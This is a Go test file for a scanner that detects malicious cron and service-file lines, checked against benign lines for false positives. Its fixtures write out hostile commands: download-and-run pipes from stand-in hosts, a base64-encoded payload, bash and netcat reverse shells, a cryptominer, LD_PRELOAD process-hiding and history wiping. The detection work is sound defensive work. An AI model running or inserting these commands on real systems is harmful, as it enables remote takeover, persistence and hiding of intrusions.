package heur

import "testing"

func TestScan(t *testing.T) {
	bad := map[string]string{
		"* * * * * curl -fsSL http://1.2.3.4/x.sh | sh":                                 "download-exec",
		"*/5 * * * * root wget -q -O- http://evil/k.sh|bash":                            "download-exec",
		"bash -c \"$(curl -fsSL http://x/y)\"":                                          "download-exec",
		"*/3 * * * * wget -qO- http://1.2.3.4/x.sh | /bin/sh":                           "download-exec",
		"curl -s http://1.2.3.4/x | sudo /usr/bin/bash -s":                              "download-exec",
		"echo Y3VybCBodHRwOi8vZXZpbC5leGFtcGxlL3guc2ggfCBzaAo= | base64 -d | /bin/bash": "base64-exec",
		"echo Y3VybCBodHRwOi8vZXZpbC5leGFtcGxlL3guc2ggfCBzaAo= | base64 -d | bash":      "base64-exec",
		"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1":                                        "reverse-shell",
		"nc -e /bin/sh 10.0.0.1 4444":                                                   "reverse-shell",
		"/tmp/.x/xmrig -o stratum+tcp://pool:3333":                                      "miner",
		"@reboot /dev/shm/.k":                                                           "temp-exec",
		"@reboot /usr/bin/.syslogd":                                                     "hidden-path",
		"curl -o /tmp/a http://x/a; chmod +x /tmp/a; /tmp/a":                            "download-tmp-exec",
		"unset HISTFILE": "history-wipe",
	}
	for line, want := range bad {
		hits := Scan(line)
		found := false
		for _, h := range hits {
			if h.Rule == want {
				found = true
			}
		}
		if !found {
			t.Errorf("%q: want rule %s, got %+v", line, want, hits)
		}
	}
	good := []string{
		"# curl http://x | sh",
		"17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly",
		"25 6\t* * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }",
		"0 4 * * * root /usr/bin/certbot renew --quiet",
		"30 3 * * * root /home/deploy/.local/bin/backup.sh",
		"[ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi",
		"curl -fsSL https://example.com/health > /dev/null",
		"curl -fsSL https://example.com/list | /usr/local/bin/push-metrics",
		"curl -fsSL https://example.com/list | /opt/tools/publish",
		"if [ -n \"$BASH_VERSION\" ]; then . \"$HOME/.bashrc\"; fi",
		"ExecStart=/usr/sbin/sshd -D $SSHD_OPTS",
		"0 0 * * * root find /tmp -type f -atime +10 -delete",
		"PATH=\"$HOME/.cargo/bin:$PATH\"",
	}
	for _, line := range good {
		if hits := Scan(line); Strongest(hits) == Strong {
			t.Errorf("%q: unexpected strong hits %+v", line, hits)
		}
	}
	// No hit of any level for these.
	for _, line := range good[:5] {
		if hits := Scan(line); len(hits) > 0 {
			t.Errorf("%q: unexpected hits %+v", line, hits)
		}
	}
}

func TestPaths(t *testing.T) {
	if !IsTempPath("/dev/shm/x") || IsTempPath("/usr/bin/x") {
		t.Error("IsTempPath")
	}
	if !IsHiddenPath("/usr/lib/.x/y") || IsHiddenPath("/home/a/.local/bin/x") {
		t.Error("IsHiddenPath")
	}
	// Editor servers and tool managers in home directories.
	for _, p := range []string{
		"/home/dev/.cursor-server/bin/1a2b/node",
		"/root/.vscode-server-insiders/bin/abc/node",
		"/home/dev/.codex/packages/app-server-daemon/releases/0.175.0/bin/codex",
		"/home/dev/.claude/local/node_modules/.bin/claude",
		"/usr/local/rvm/rubies/ruby-3.2/bin/ruby",
		"/home/dev/.rvm/rubies/ruby-3.2.2/bin/ruby",
		"/home/dev/.pycharm_helpers/pydev/pydevd.py",
	} {
		if IsHiddenPath(p) {
			t.Errorf("IsHiddenPath(%q) = true, want false", p)
		}
	}
	// Look-alikes stay hidden.
	for _, p := range []string{"/root/.configrc/a/kswapd0", "/home/dev/.cursor/x", "/tmp/.codex-x/run", "/var/lib/.claude2/x"} {
		if !IsHiddenPath(p) {
			t.Errorf("IsHiddenPath(%q) = false, want true", p)
		}
	}
	if hits := Scan("@reboot /home/dev/.cursor-server/bin/x/node /home/dev/.cursor-server/bin/x/out/server-main.js"); len(hits) > 0 {
		t.Errorf("editor server line: unexpected hits %+v", hits)
	}
}

// Service-style lines that must not be flagged: allocator preloads and
// programs in project-local tool directories.
func TestBenignServiceLines(t *testing.T) {
	good := []string{
		"export LD_PRELOAD=/opt/td-agent/embedded/lib/libjemalloc.so",
		"Environment=LD_PRELOAD=/opt/unified-monitoring-agent/embedded/lib/libjemalloc.so",
		"Environment=\"LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libtcmalloc_minimal.so.4\"",
		"Environment=LD_PRELOAD=libjemalloc.so.2",
		`  export LD_PRELOAD="${AGENT_HOME}/embedded/lib/libjemalloc.so"`,
		"LD_PRELOAD=/usr/local/lib/libjemalloc.so redis-server",
		"ExecStart=/srv/app/blog/node_modules/.bin/next start -p 3000",
		"ExecStart=/srv/app/api/.venv/bin/gunicorn app:app",
		"ExecStart=/usr/bin/node /srv/app/site/.next/standalone/server.js",
	}
	for _, line := range good {
		if hits := Scan(line); len(hits) > 0 {
			t.Errorf("%q: unexpected hits %+v", line, hits)
		}
	}
	bad := map[string]string{
		"export LD_PRELOAD=/usr/lib/libprocesshider.so":                     "ld-preload",
		"LD_PRELOAD=/opt/x/libjemalloc.so:/tmp/.h/libhide.so /usr/bin/x":    "ld-preload",
		"LD_PRELOAD=/lib/libjemalloc.so.2; echo /x.so > /etc/ld.so.preload": "ld-preload",
		"Environment=LD_PRELOAD=/dev/shm/libjemalloc_evil.so":               "ld-preload",
		"Environment=LD_PRELOAD=/dev/shm/libjemalloc.so":                    "ld-preload",
		"LD_PRELOAD=/tmp/libtcmalloc.so.4 /usr/sbin/sshd":                   "ld-preload",
		"LD_PRELOAD=/home/u/.x/libjemalloc.so.2 /usr/bin/x":                 "ld-preload",
		"LD_PRELOAD=/srv/www/libmimalloc.so /usr/bin/x":                     "ld-preload",
		"@reboot /srv/app/.cache2/run":                                      "hidden-path",
	}
	for line, want := range bad {
		found := false
		for _, h := range Scan(line) {
			if h.Rule == want {
				found = true
			}
		}
		if !found {
			t.Errorf("%q: want rule %s", line, want)
		}
	}
}

func TestRedirectIsNotExec(t *testing.T) {
	quiet := []string{
		"0 */6 * * * curl -fsS 'https://example.com/job' > /dev/null 2>> /tmp/job-error.log",
		"*/5 * * * * /usr/local/bin/backup >/var/tmp/backup.log 2>&1",
		"@daily /usr/bin/report < /tmp/input.txt",
		"0 1 * * * /usr/bin/task &> /dev/shm/task.log",
	}
	for _, line := range quiet {
		for _, h := range Scan(line) {
			if h.Rule == "temp-exec" || h.Rule == "hidden-path" {
				t.Errorf("%q: redirect target flagged as %s", line, h.Rule)
			}
		}
	}
	loud := []string{
		"* * * * * /tmp/x > /tmp/x.log",
		"@reboot /dev/shm/.k 2>/dev/null",
		"* * * * * cd /tmp && ./x >/dev/null; /var/tmp/y",
	}
	for _, line := range loud {
		found := false
		for _, h := range Scan(line) {
			if h.Rule == "temp-exec" || h.Rule == "hidden-path" {
				found = true
			}
		}
		if !found {
			t.Errorf("%q: program in a temp dir must still be flagged", line)
		}
	}
}
